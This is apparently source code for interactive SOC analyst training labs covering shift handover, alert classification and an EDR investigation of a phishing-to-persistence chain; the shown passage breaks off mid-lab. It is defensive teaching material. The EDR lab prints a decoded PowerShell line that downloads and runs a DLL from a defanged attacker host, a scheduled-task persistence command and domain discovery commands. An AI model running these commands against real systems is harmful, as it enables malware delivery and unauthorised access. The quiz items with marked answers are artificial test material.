// SHADOWXLAB — Gold Standard Expanded Labs for SOC L1 Modules 10–19
// Full 7-phase flow with embedded evidence data
import { LabDefinition } from './LabEngine';

// ═══════════════════════════════════════════════════════════════
// MODULE 10: SOC Operations & Workflow
// ═══════════════════════════════════════════════════════════════
export const module10ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m10-shift-handover-deep',
    title: 'SOC Shift Handover & Queue Management — Complete Operational Workflow',
    description: 'Experience a complete SOC shift transition: review open cases, document active investigations, manage SLA timers, and communicate effectively with the incoming analyst. Handle pressure from management while maintaining operational integrity.',
    moduleId: 10,
    difficulty: 'intermediate',
    duration: 40,
    objectives: [
      'Complete professional shift handover documentation',
      'Prioritize open cases by SLA urgency and severity',
      'Communicate investigation status clearly',
      'Handle management escalation requests during handover',
      'Manage queue load balancing between shifts'
    ],
    prerequisites: ['Module 9: SIEM', 'Module 11: Alert Triage'],
    passingScore: 75,
    tags: ['soc', 'operations', 'handover', 'documentation', 'communication'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'The SOC Shift Lifecycle',
        instruction: 'A SOC operates 24/7/365 in rotating shifts. At Apex Global Holdings:\n\n• Morning Shift: 06:00 – 14:00\n• Afternoon Shift: 14:00 – 22:00\n• Night Shift: 22:00 – 06:00\n\nEach shift overlap has a 30-minute handover window. Poor handovers cause:\n• Dropped investigations (threats go undetected)\n• Duplicated work (wasted analyst hours)\n• SLA breaches (contractual penalties)\n• Missed context (wrong decisions)',
        learningOutcome: 'Understand the critical role of shift handovers in 24/7 SOC operations',
        terminalOutput: [
          '[SOC] Current shift: Afternoon (14:00-22:00)',
          '[SOC] Analyst on duty: YOU',
          '[SOC] Shift ending in: 25 minutes',
          '[SOC] Incoming analyst: Priya Sharma (Night Shift)',
          '[SOC] Handover window: 21:35 – 22:05'
        ]
      },
      {
        id: 1,
        phase: 'concept',
        title: 'The Handover Document Structure',
        instruction: 'Every AGH SOC handover document includes:\n\n1. SHIFT SUMMARY — High-level overview of shift activity\n2. OPEN CASES — Active investigations with status and next steps\n3. ESCALATED ITEMS — Cases sent to L2/IR with pending updates\n4. SLA STATUS — Cases approaching or breaching SLA deadlines\n5. ENVIRONMENT NOTES — System issues, maintenance windows, known outages\n6. PRIORITY GUIDANCE — What incoming analyst should focus on first\n\nThis is NOT optional documentation — it is a professional obligation.',
        learningOutcome: 'Know the structure and components of a handover document',
        terminalOutput: [
          '[HANDOVER] Template loaded: AGH-SOC-HANDOVER-v3.2',
          '[HANDOVER] Sections: 6 required, 2 optional',
          '[HANDOVER] Quality score target: 90%+'
        ]
      },
      {
        id: 2,
        phase: 'tool_intro',
        title: 'Your Shift Dashboard — Current State',
        instruction: 'Here is your end-of-shift dashboard:\n\nALERT QUEUE STATUS:\n• Total alerts processed today: 47\n• Closed as FP: 31\n• Escalated to L2: 4\n• Still open: 3\n\nOPEN CASES:\n• INC-2024-0891: CRITICAL — Ransomware IOC on SRV-FIN-02 (Escalated to L2, awaiting containment confirmation)\n• INC-2024-0894: HIGH — Suspicious outbound DNS to known C2 domain from WKS-HR-015 (Investigation in progress, 40% complete)\n• ALT-77231: MEDIUM — Failed SSH brute force on srv-web-01 (Source IP blocked, monitoring for recurrence)\n\nSLA STATUS:\n• INC-0891: Resolution SLA in 2 hours (on track)\n• INC-0894: Response SLA met, investigation SLA in 4 hours\n• ALT-77231: Within SLA',
        learningOutcome: 'Read and interpret end-of-shift dashboard state',
        terminalOutput: [
          '[QUEUE] Processed: 47 | Closed: 31 FP | Escalated: 4 | Open: 3',
          '[SLA] INC-0891: 2h remaining | INC-0894: 4h remaining',
          '[ALERT] No new Critical alerts in queue'
        ]
      },
      {
        id: 3,
        phase: 'guided',
        title: 'Prioritize Your Handover',
        instruction: 'You have 25 minutes until shift ends. Three open cases need handover documentation.\n\nWhich case do you document FIRST in your handover?',
        validation: {
          type: 'select',
          options: [
            { id: 'critical', label: 'INC-0891 (CRITICAL — Ransomware IOC, tightest SLA, escalated but awaiting confirmation)', isCorrect: true },
            { id: 'high', label: 'INC-0894 (HIGH — C2 DNS, investigation in progress)', isCorrect: false },
            { id: 'medium', label: 'ALT-77231 (MEDIUM — SSH brute force, already mitigated)', isCorrect: false },
            { id: 'alphabetical', label: 'Document in ticket number order', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Always document highest severity + tightest SLA first. The incoming analyst needs INC-0891 context immediately — it could escalate during night shift.',
            incorrect: 'Priority handover = Severity × SLA urgency. INC-0891 is CRITICAL with only 2 hours on the SLA clock.'
          }
        },
        learningOutcome: 'Prioritize handover documentation by risk and SLA'
      },
      {
        id: 4,
        phase: 'guided',
        title: 'Document INC-0891 for Handover',
        instruction: 'Write the handover entry for INC-0891:\n\nCase: INC-2024-0891 | Ransomware IOC on SRV-FIN-02\nStatus: Escalated to L2 (Ravi Kumar) at 19:45\nWhat happened: EDR flagged vssadmin.exe (shadow copy deletion) + file encryption pattern on SRV-FIN-02\nCurrent state: L2 is performing memory dump, network isolation pending approval from IT Ops\nSLA: Resolution due by 23:30\n\nWhat is the MOST CRITICAL piece of information for the night analyst?',
        validation: {
          type: 'select',
          options: [
            { id: 'pending', label: 'Network isolation is PENDING — if L2 hasn\'t confirmed by 22:30, escalate to SOC Manager', isCorrect: true },
            { id: 'vssadmin', label: 'The vssadmin command that triggered the alert', isCorrect: false },
            { id: 'time', label: 'The exact time the alert fired', isCorrect: false },
            { id: 'edr', label: 'Which EDR product detected it', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! The ACTIONABLE next step is what matters: containment is pending, and if not confirmed soon, the night analyst must escalate. This prevents the investigation from stalling.',
            incorrect: 'Technical details matter, but the incoming analyst needs to know: What action is pending? What do they need to do? When should they escalate?'
          }
        },
        learningOutcome: 'Document actionable next steps for incoming analysts'
      },
      {
        id: 5,
        phase: 'demo',
        title: 'Complete Handover Document — Example',
        instruction: 'Here is the complete handover document you would produce:\n\n═══ AGH SOC SHIFT HANDOVER ═══\nDate: 2024-03-15 | Shift: Afternoon (14:00-22:00) | Analyst: [You]\n\nSHIFT SUMMARY:\n• 47 alerts processed, 31 FP, 4 escalated, 3 open\n• 1 CRITICAL ransomware IOC investigation (INC-0891)\n• No P1 SLA breaches\n\n🔴 INC-2024-0891 | CRITICAL | Ransomware IOC\n  Status: Escalated to L2 (Ravi Kumar)\n  Pending: Network isolation of SRV-FIN-02 (awaiting IT Ops)\n  ACTION NEEDED: If no isolation confirmation by 22:30, escalate to SOC Manager\n  SLA: Resolution by 23:30\n  Contact: Ravi Kumar (L2) — ext. 4521\n\n🟡 INC-2024-0894 | HIGH | Suspicious C2 DNS\n  Status: 40% investigated, DNS queries to malicious-cdn[.]xyz\n  Finding so far: WKS-HR-015 querying C2 domain every 60 seconds (beaconing)\n  ACTION NEEDED: Check if host was isolated, verify proxy block is in place\n  SLA: Investigation complete by 01:30\n\n🟢 ALT-77231 | MEDIUM | SSH Brute Force\n  Status: Mitigated — source IP 45.133.1.88 blocked at firewall\n  ACTION NEEDED: Monitor for same source from different IP\n  SLA: Within limits\n\nENVIRONMENT:\n• Scheduled maintenance on SRV-DB-03 at 02:00 (expected alerts, not real incidents)\n• SIEM delayed ingestion from cloud endpoints — known issue, fix ETA tomorrow',
        learningOutcome: 'See a complete, professional handover document',
        terminalOutput: [
          '[HANDOVER] Document quality: 95%',
          '[HANDOVER] All open cases documented',
          '[HANDOVER] SLA deadlines included',
          '[HANDOVER] Contact information provided',
          '[HANDOVER] Environment notes added'
        ]
      },
      {
        id: 6,
        phase: 'hands_on',
        title: 'Manager Interruption During Handover',
        instruction: 'While writing your handover, you receive:\n\n📧 SOC Manager: "CISO wants a status update on the ransomware case for the board meeting tomorrow. Send me a summary in 10 minutes."\n\nYou have 15 minutes left in your shift, handover is 70% complete, and the incoming analyst arrives in 10 minutes.\n\nHow do you handle this?',
        validation: {
          type: 'select',
          options: [
            { id: 'brief_and_continue', label: 'Send manager a 3-line summary of INC-0891 status, then complete handover — handover cannot be skipped', isCorrect: true },
            { id: 'full_report', label: 'Stop handover and write a detailed report for the CISO', isCorrect: false },
            { id: 'ignore', label: 'Ignore the manager — handover is more important', isCorrect: false },
            { id: 'delegate', label: 'Ask the incoming analyst to write the manager\'s report', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Quick 3-line status (what happened, current state, next step) satisfies the manager without compromising handover. Both are important, but handover is time-critical — the manager\'s report can be expanded later.',
            incorrect: 'Balance both obligations: brief status for manager (3 lines), then complete handover. Never skip handover — it directly impacts the next 8 hours of SOC coverage.'
          }
        },
        learningOutcome: 'Balance management requests with operational handover obligations',
        consequence: {
          correct: { message: 'Manager satisfied, handover on track', terminalOutput: ['[MGMT] Status sent: 3-line summary', '[HANDOVER] Continuing documentation...'] },
          incorrect: { message: 'Handover compromised — night analyst starts blind', riskScoreChange: 15 }
        }
      },
      {
        id: 7,
        phase: 'hands_on',
        title: 'Verbal Handover Delivery',
        instruction: 'Priya (night analyst) arrives at 21:45. You have 5 minutes for verbal handover.\n\nShe asks: "Anything I need to worry about tonight?"\n\nWhich response is BEST?',
        validation: {
          type: 'select',
          options: [
            { id: 'structured', label: '"Three open cases. Top priority: INC-0891, ransomware on SRV-FIN-02 — L2 doing containment, if no confirmation by 22:30, escalate to manager. Second: C2 beaconing from HR workstation — check proxy block. Third: SSH brute force, already mitigated, just monitor."', isCorrect: true },
            { id: 'vague', label: '"Pretty quiet shift, couple of things in the queue, check the handover doc."', isCorrect: false },
            { id: 'dump', label: 'Read the entire handover document word by word', isCorrect: false },
            { id: 'nothing', label: '"Nothing major, good luck tonight!"', isCorrect: false }
          ],
          feedback: {
            correct: 'Perfect! Structured verbal handover: Priority order, case ID, what it is, current status, and what THEY need to do. This is professional SOC communication.',
            incorrect: 'Verbal handover must be: concise, prioritized, actionable. Tell them WHAT they need to do, not just what happened.'
          }
        },
        learningOutcome: 'Deliver clear, actionable verbal handover briefings'
      },
      {
        id: 8,
        phase: 'interpret',
        title: 'Handover Quality Assessment',
        instruction: 'Rate these handover practices:\n\nWhich of these should ALWAYS be included in a SOC handover?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'next_steps', label: 'Next steps with specific deadlines for each open case', isCorrect: true },
            { id: 'contacts', label: 'Contact info for L2/IR team members handling escalated cases', isCorrect: true },
            { id: 'env', label: 'Known maintenance windows to avoid false positive confusion', isCorrect: true },
            { id: 'sla', label: 'SLA countdown for each open case', isCorrect: true },
            { id: 'personal', label: 'Personal opinions about whether alerts are real', isCorrect: false }
          ],
          feedback: {
            correct: 'Excellent! All four: next steps, contacts, environment context, and SLA status are mandatory for professional handover.',
            incorrect: 'Focus on actionable information: next steps, contacts, environment context, SLA deadlines. Skip opinions — provide evidence instead.'
          }
        },
        learningOutcome: 'Evaluate handover quality against professional standards'
      },
      {
        id: 9,
        phase: 'takeaway',
        title: 'SOC Shift Handover Mastery',
        instruction: 'You have completed a full shift handover under real operational pressure.\n\nKey skills demonstrated:\n✓ Prioritize open cases by severity and SLA urgency\n✓ Document actionable next steps, not just what happened\n✓ Include contact information and SLA deadlines\n✓ Handle management interruptions without compromising handover\n✓ Deliver structured verbal briefings\n✓ Note environment context (maintenance, known issues)\n\nA good handover is the difference between a SOC that catches threats and one that lets them slip through the cracks.',
        learningOutcome: 'Execute professional SOC shift handovers under pressure',
        terminalOutput: [
          '[LAB] ═══════════════════════════════════════',
          '[LAB] SOC SHIFT HANDOVER — COMPLETE',
          '[LAB] ═══════════════════════════════════════',
          '[LAB] Handover quality: PROFESSIONAL',
          '[LAB] Achievement: Reliable Teammate 🤝',
          '[LAB] Night shift analyst: Fully briefed'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 11: Alert Triage & Classification
// ═══════════════════════════════════════════════════════════════
export const module11ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m11-fp-identification-deep',
    title: 'False Positive vs True Positive — Mastering Alert Classification',
    description: 'Analyze 5 real-world alert scenarios with embedded SIEM data, process trees, and threat intelligence. Classify each as TP, FP, or Benign TP, document your reasoning, and recommend detection tuning — the core skill of every L1 analyst.',
    moduleId: 11,
    difficulty: 'intermediate',
    duration: 45,
    objectives: [
      'Classify alerts accurately with evidence-based reasoning',
      'Identify false positive patterns for detection tuning',
      'Differentiate between FP, TP, and Benign TP',
      'Document classification decisions with proper justification',
      'Recommend SIEM rule tuning to reduce alert fatigue'
    ],
    prerequisites: ['Module 9: SIEM Fundamentals'],
    passingScore: 75,
    tags: ['triage', 'false-positive', 'true-positive', 'classification', 'tuning'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'The Alert Classification Spectrum',
        instruction: 'Alert classification is NOT binary. The full spectrum:\n\n• TRUE POSITIVE (TP) — Real attack, requires response\n• FALSE POSITIVE (FP) — Benign activity incorrectly flagged\n• BENIGN TRUE POSITIVE (BTP) — Rule fired correctly on real activity, but activity is authorized/expected\n• FALSE NEGATIVE (FN) — Real attack NOT detected (discovered later)\n\nAt AGH, the current FP rate is 68%. Your job: classify accurately AND recommend tuning to reduce that rate.',
        learningOutcome: 'Understand the full alert classification spectrum including Benign TP',
        terminalOutput: [
          '[SOC] Daily alert volume: 847',
          '[SOC] Current FP rate: 68%',
          '[SOC] Avg time per alert: 4.2 minutes',
          '[SOC] Target FP rate: <40%',
          '[SOC] Your classification accuracy: Tracking...'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'Evidence Sources for Classification',
        instruction: 'To classify an alert, you must check MULTIPLE evidence sources:\n\n1. SIEM ALERT DETAILS — What rule fired? What data matched?\n2. RAW LOGS — The actual events behind the alert\n3. ASSET INVENTORY — Is this a server, workstation, or service account?\n4. CHANGE MANAGEMENT — Was there approved maintenance?\n5. THREAT INTELLIGENCE — Is the IOC known malicious?\n6. BEHAVIORAL BASELINE — Is this normal for this user/system?\n\nNever classify based on the alert title alone.',
        learningOutcome: 'Know which evidence sources to check before classifying alerts',
        terminalOutput: [
          '[EVIDENCE] SIEM: Alert details and raw logs',
          '[EVIDENCE] CMDB: Asset ownership and role',
          '[EVIDENCE] Change Mgmt: Approved maintenance windows',
          '[EVIDENCE] TI Feed: IOC reputation lookup',
          '[EVIDENCE] UEBA: User behavior baseline'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Alert #1 — Suspicious PowerShell (Service Account)',
        instruction: 'SIEM ALERT: "Suspicious PowerShell Execution"\n\nAlert Details:\n• Rule: Encoded PowerShell Command Detected\n• User: svc-backup\n• Host: SRV-BACKUP-01\n• Command: powershell.exe -enc UwB0AGEAcgB0AC0AQgBhAGMAawB1AHAA\n• Time: 02:00:00 (runs daily)\n• Decoded command: Start-Backup -Path "D:\\Data" -Destination "\\\\NAS-01\\Backups"\n\nChange Management: CM-4521 — "Nightly backup job" approved 6 months ago\nAsset: SRV-BACKUP-01 is the designated backup server\nTI: No IOCs matched\n\nClassification?',
        validation: {
          type: 'select',
          options: [
            { id: 'btp', label: 'Benign True Positive — Rule fired correctly on encoded PS, but it\'s an approved backup job', isCorrect: true },
            { id: 'fp', label: 'False Positive — The rule shouldn\'t have fired', isCorrect: false },
            { id: 'tp', label: 'True Positive — Encoded PowerShell is always malicious', isCorrect: false },
            { id: 'investigate', label: 'Need more investigation before classifying', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! This is a Benign TP — the rule correctly detected encoded PowerShell (it\'s doing its job), but the activity is legitimate. Recommendation: Add svc-backup on SRV-BACKUP-01 to the allowlist for this rule.',
            incorrect: 'The rule fired correctly (encoded PS IS present) so it\'s not a false positive. But the activity is authorized — making it a Benign True Positive. The fix is tuning, not ignoring.'
          }
        },
        learningOutcome: 'Classify Benign True Positives and recommend tuning'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Alert #2 — External SSH Login',
        instruction: 'SIEM ALERT: "SSH Login from External IP"\n\nAlert Details:\n• Rule: SSH Auth Success from Non-Whitelisted IP\n• User: devops_admin\n• Host: srv-web-01 (Production web server)\n• Source IP: 103.21.58.77\n• Time: 23:15 IST (outside business hours)\n• Logon method: Password authentication (not key-based)\n\nTI Lookup: 103.21.58.77\n• ISP: Residential broadband (Mumbai)\n• Reputation: Clean (no flags)\n• Not in AGH VPN range\n\nAsset: srv-web-01 is internet-facing production\nChange Mgmt: No approved changes for tonight\nUser Profile: devops_admin typically logs in via VPN (10.0.5.x range)\n\nClassification?',
        validation: {
          type: 'select',
          options: [
            { id: 'tp', label: 'TRUE POSITIVE — Unauthorized external SSH access to production server, password auth, off-hours, no VPN', isCorrect: true },
            { id: 'btp', label: 'Benign TP — DevOps admin working from home', isCorrect: false },
            { id: 'fp', label: 'False Positive — IP is clean', isCorrect: false },
            { id: 'need_more', label: 'Need to call the user first', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Multiple red flags: external IP (not VPN), password auth (not key-based), off-hours, no change management. Even if the IP is "clean," the ACCESS PATTERN is wrong. This could be credential theft. Escalate to L2 and verify with user through a SEPARATE channel.',
            incorrect: 'Clean IP ≠ safe. The ACCESS PATTERN matters: devops_admin always uses VPN, never direct SSH with password. This deviates from baseline behavior. Treat as TP until proven otherwise.'
          }
        },
        learningOutcome: 'Classify alerts by behavioral deviation, not just IOC reputation',
        consequence: {
          correct: { message: 'Potential credential compromise flagged!', terminalOutput: ['[TRIAGE] TP confirmed: Unauthorized SSH access pattern', '[ACTION] L2 notified, user verification initiated'] },
          incorrect: { message: 'Unauthorized access missed — attacker maintains access', riskScoreChange: 15 }
        }
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Alert #3 — DNS Query to Suspicious Domain',
        instruction: 'SIEM ALERT: "DNS Query to Newly Registered Domain"\n\nAlert Details:\n• Rule: DNS request to domain <30 days old\n• Host: WKS-MKT-008 (Marketing workstation)\n• Domain queried: promo-analytics-dashboard[.]com\n• Registration date: 12 days ago\n• DNS queries: 1 (single query at 10:30 AM)\n• HTTP request: GET /track?campaign=spring2024\n\nTI Lookup: promo-analytics-dashboard[.]com\n• Category: Marketing/Analytics\n• Reputation: Unknown (too new)\n• SSL: Valid Let\'s Encrypt cert\n• Registrant: Privacy protected\n\nContext: Marketing team sent company-wide email yesterday about new analytics tool for spring campaign tracking.\n\nClassification?',
        validation: {
          type: 'select',
          options: [
            { id: 'btp', label: 'Benign TP — New marketing tool accessed by marketing user, matches internal announcement', isCorrect: true },
            { id: 'tp', label: 'True Positive — New domain with privacy-protected registration is suspicious', isCorrect: false },
            { id: 'fp', label: 'False Positive — Marketing tools are always safe', isCorrect: false },
            { id: 'investigate', label: 'Block the domain and investigate for 2 hours', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Context matters: marketing announcement + marketing user + single query + campaign-related URL path = legitimate new tool. However, document it and verify with Marketing team lead to confirm the tool is approved. Good practice: ask marketing to submit a whitelist request.',
            incorrect: 'While new domains ARE suspicious, you must check context. Marketing announced this tool, the user is from Marketing, and the URL path matches a campaign. Single query (not beaconing) further reduces suspicion.'
          }
        },
        learningOutcome: 'Use organizational context to classify alerts accurately'
      },
      {
        id: 5,
        phase: 'hands_on',
        title: 'Alert #4 — Lateral Movement via PsExec',
        instruction: 'SIEM ALERT: "PsExec Lateral Movement Detected"\n\nAlert Details:\n• Rule: PsExec execution between workstations\n• Source: WKS-FIN-042 (10.0.2.42)\n• Destination: WKS-FIN-043 (10.0.2.43), WKS-FIN-044 (10.0.2.44)\n• User: john.chen (Finance analyst — NOT IT staff)\n• Time: 14:22 (business hours)\n• Process chain: explorer.exe → cmd.exe → psexec.exe -s \\\\WKS-FIN-043 cmd.exe\n\nAsset Context:\n• WKS-FIN-042: John Chen\'s workstation\n• john.chen has NO admin rights on other workstations\n• PsExec is NOT in approved Finance tools\n\nRecent Events on WKS-FIN-042:\n• 14:15 — Outlook opened attachment: "Q4_Report.xlsm"\n• 14:18 — powershell.exe spawned by excel.exe\n• 14:20 — net.exe executed (domain enumeration)\n• 14:22 — psexec.exe lateral movement\n\nClassification?',
        validation: {
          type: 'select',
          options: [
            { id: 'tp', label: 'TRUE POSITIVE — Attack chain: malicious macro → PowerShell → discovery → lateral movement. Finance user should NOT have PsExec.', isCorrect: true },
            { id: 'btp', label: 'Benign TP — IT admin helping finance user', isCorrect: false },
            { id: 'fp', label: 'False Positive — Business hours activity', isCorrect: false },
            { id: 'need_more', label: 'Need 24 hours to investigate', isCorrect: false }
          ],
          feedback: {
            correct: 'Excellent! Classic attack chain: Email → Macro → PowerShell → Discovery → Lateral Movement. The process tree (outlook → excel → powershell → net → psexec) is textbook malware behavior. Finance users never have PsExec. IMMEDIATE escalation required.',
            incorrect: 'The process tree tells the story: Outlook attachment → Excel macro → PowerShell → network discovery → PsExec. This is a multi-stage attack, not normal Finance activity.'
          }
        },
        learningOutcome: 'Identify multi-stage attack chains from process tree evidence',
        consequence: {
          correct: { message: 'Attack chain identified!', terminalOutput: ['[CRITICAL] Multi-stage attack confirmed', '[MITRE] T1566.001 → T1059.001 → T1087 → T1570', '[ACTION] Immediate containment: Isolate WKS-FIN-042, 043, 044'] },
          incorrect: { message: 'Attack progressing — more hosts compromised', riskScoreChange: 25 }
        }
      },
      {
        id: 6,
        phase: 'interpret',
        title: 'Classification Summary & Tuning Recommendations',
        instruction: 'Based on your analysis, which alerts should trigger SIEM rule tuning?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'backup_ps', label: 'Alert #1: Add svc-backup@SRV-BACKUP-01 to PowerShell encoding allowlist', isCorrect: true },
            { id: 'marketing', label: 'Alert #3: Create process for marketing to pre-whitelist new tool domains', isCorrect: true },
            { id: 'ssh', label: 'Alert #2: Reduce SSH alert sensitivity', isCorrect: false },
            { id: 'psexec', label: 'Alert #4: Disable PsExec detection rule', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Tune rules for known-good patterns (backup job, approved tools). NEVER reduce sensitivity for rules that caught real attacks (#2, #4).',
            incorrect: 'Only tune rules for confirmed benign patterns. Never weaken rules that detect real threats.'
          }
        },
        learningOutcome: 'Recommend targeted detection tuning without reducing security'
      },
      {
        id: 7,
        phase: 'takeaway',
        title: 'Alert Classification Mastery',
        instruction: 'You classified 4 real-world alerts with embedded evidence.\n\nKey lessons:\n✓ Check MULTIPLE evidence sources — never classify on alert title alone\n✓ Benign TP ≠ False Positive — the rule worked, the activity is just authorized\n✓ Behavioral deviation matters more than IOC reputation\n✓ Process trees reveal attack chains\n✓ Context (change management, announcements) resolves ambiguity\n✓ Tune for known-good, never weaken rules that catch real threats',
        learningOutcome: 'Classify alerts accurately using evidence-based analysis',
        terminalOutput: [
          '[LAB] ═══════════════════════════════════════',
          '[LAB] ALERT CLASSIFICATION — COMPLETE',
          '[LAB] ═══════════════════════════════════════',
          '[LAB] Accuracy: Tracking against gold standard',
          '[LAB] Achievement: Noise Filter Expert 🔇'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 12: Endpoint Security & EDR
// ═══════════════════════════════════════════════════════════════
export const module12ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m12-edr-investigation-deep',
    title: 'EDR Investigation — Phishing to Persistence Attack Chain',
    description: 'Use EDR telemetry to investigate a complete attack chain: phishing email → malicious macro → PowerShell execution → credential dumping → scheduled task persistence. Build the full process tree and identify every MITRE ATT&CK technique.',
    moduleId: 12,
    difficulty: 'intermediate',
    duration: 45,
    objectives: [
      'Navigate EDR process tree and timeline views',
      'Trace attack chains from initial access to persistence',
      'Identify credential harvesting techniques',
      'Map each attack phase to MITRE ATT&CK',
      'Determine containment and remediation actions'
    ],
    prerequisites: ['Module 11: Alert Triage', 'Module 7: OS Logs'],
    passingScore: 75,
    tags: ['edr', 'endpoint', 'process-tree', 'persistence', 'credential-access'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'EDR — Your Endpoint Investigation Platform',
        instruction: 'EDR (Endpoint Detection & Response) records EVERYTHING that happens on an endpoint:\n\n• Process creation/termination (with command lines)\n• File creation/modification/deletion\n• Network connections (with destination IPs)\n• Registry modifications\n• DLL loads\n• User logon events\n\nAt AGH, CrowdStrike Falcon monitors all 54 endpoints and 12 servers. When an alert fires, EDR gives you the full story — past, present, and future activity on that host.',
        learningOutcome: 'Understand EDR capabilities and data sources',
        terminalOutput: [
          '[EDR] CrowdStrike Falcon — Connected',
          '[EDR] Endpoints monitored: 66',
          '[EDR] Alert: HIGH — Suspicious Process Chain on WKS-FIN-042',
          '[EDR] Loading process tree...'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'Reading an EDR Process Tree',
        instruction: 'EDR process trees show parent → child relationships:\n\nProcess Tree for WKS-FIN-042 (14:15 - 14:35):\n\nexplorer.exe (PID 1204)\n└── outlook.exe (PID 3847)\n    └── WINWORD.EXE (PID 5102) — opened "Bonus_Structure_2024.docm"\n        └── powershell.exe (PID 6234) — "-enc JABjAGwAaQBlAG4AdA..."\n            ├── whoami.exe (PID 6301)\n            ├── ipconfig.exe (PID 6302)\n            ├── net.exe (PID 6310) — "net user /domain"\n            ├── net.exe (PID 6315) — "net group \\"Domain Admins\\" /domain"\n            └── rundll32.exe (PID 6401) — loaded "C:\\Users\\john.chen\\AppData\\Local\\Temp\\update.dll"\n                └── schtasks.exe (PID 6502) — "/create /tn \\"WindowsHealthCheck\\" /tr \\"rundll32.exe update.dll,Main\\" /sc onlogon"\n\nEach line = a process. The hierarchy shows WHO spawned WHOM.',
        learningOutcome: 'Read and interpret EDR process trees',
        terminalOutput: [
          '[EDR] Process tree loaded: 9 processes in chain',
          '[EDR] Suspicious: Word spawning PowerShell',
          '[EDR] Suspicious: Encoded command execution',
          '[EDR] Suspicious: Discovery commands (whoami, net)',
          '[EDR] CRITICAL: Persistence mechanism detected (schtasks)'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Identify the Initial Access Vector',
        instruction: 'From the process tree:\n\nexplorer.exe → outlook.exe → WINWORD.EXE ("Bonus_Structure_2024.docm")\n\nThe file extension ".docm" means:\n• .doc = Word document\n• .docx = Word document (XML)\n• .docm = Word document WITH MACROS ⚠️\n\nThe user john.chen received this via email. What is the initial access technique?',
        validation: {
          type: 'select',
          options: [
            { id: 'phishing', label: 'T1566.001 — Phishing: Spearphishing Attachment (macro-enabled Word document)', isCorrect: true },
            { id: 'drive_by', label: 'T1189 — Drive-by Compromise', isCorrect: false },
            { id: 'exploit', label: 'T1190 — Exploit Public-Facing Application', isCorrect: false },
            { id: 'usb', label: 'T1091 — Replication Through Removable Media', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Outlook → Word (.docm) = spearphishing attachment with macro. The attacker sent john.chen a lure document ("Bonus_Structure_2024") knowing Finance employees would open it.',
            incorrect: 'The process chain starts at Outlook (email) → Word with macros (.docm). This is the textbook phishing attachment technique.'
          }
        },
        learningOutcome: 'Identify initial access vectors from EDR process trees'
      },
      {
        id: 3,
        phase: 'guided',
        title: 'Analyze the Execution Phase',
        instruction: 'The macro in the Word document spawned PowerShell with an encoded command:\n\npowershell.exe -enc JABjAGwAaQBlAG4AdAA9AE4AZQB3AC0ATwBiAGoAZQBjAHQAIA...\n\nDecoded command:\n$client = New-Object System.Net.WebClient\n$client.DownloadFile("hxxps://cdn-update[.]xyz/update.dll", "$env:TEMP\\update.dll")\nrundll32.exe "$env:TEMP\\update.dll",Main\n\nThis downloads and executes a DLL. What MITRE techniques are involved?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'ps', label: 'T1059.001 — Command and Scripting Interpreter: PowerShell', isCorrect: true },
            { id: 'download', label: 'T1105 — Ingress Tool Transfer (downloading the DLL)', isCorrect: true },
            { id: 'rundll', label: 'T1218.011 — Signed Binary Proxy Execution: Rundll32 (LOLBin)', isCorrect: true },
            { id: 'creds', label: 'T1003 — OS Credential Dumping', isCorrect: false }
          ],
          feedback: {
            correct: 'Excellent! Three techniques in one step: PowerShell for scripting, WebClient for download, and rundll32 (a legitimate Windows binary) to execute the malicious DLL. Using rundll32 is a Living-off-the-Land technique.',
            incorrect: 'Three techniques: PowerShell (T1059.001), file download (T1105), and rundll32 proxy execution (T1218.011). Credential dumping hasn\'t happened yet.'
          }
        },
        learningOutcome: 'Map execution phase to multiple MITRE ATT&CK techniques'
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Identify the Discovery Phase',
        instruction: 'After the macro executed, PowerShell ran these commands:\n\nPID 6301: whoami.exe → Output: "AGH\\john.chen"\nPID 6302: ipconfig.exe → Output: "10.0.2.42, Subnet 255.255.255.0, Gateway 10.0.2.1"\nPID 6310: net.exe user /domain → Output: [list of 247 domain users]\nPID 6315: net.exe group "Domain Admins" /domain → Output: "admin.raj, svc_admin, it.admin"\n\nWhy did the attacker run these commands?',
        validation: {
          type: 'select',
          options: [
            { id: 'recon', label: 'Discovery/Reconnaissance — Identify current user, network position, and high-value targets (Domain Admins) for next attack phase', isCorrect: true },
            { id: 'cleanup', label: 'Cleaning up evidence of the attack', isCorrect: false },
            { id: 'normal', label: 'Normal user checking their account', isCorrect: false },
            { id: 'random', label: 'Random commands with no purpose', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! This is automated discovery: "Who am I?" (whoami), "Where am I?" (ipconfig), "Who else is here?" (net user), "Who has the keys?" (Domain Admins). The attacker is planning their next move — targeting admin.raj, svc_admin, or it.admin.',
            incorrect: 'whoami + ipconfig + net user + net group "Domain Admins" = systematic discovery. The attacker is mapping the environment to find high-value targets.'
          }
        },
        learningOutcome: 'Recognize discovery/reconnaissance commands in EDR telemetry',
        consequence: {
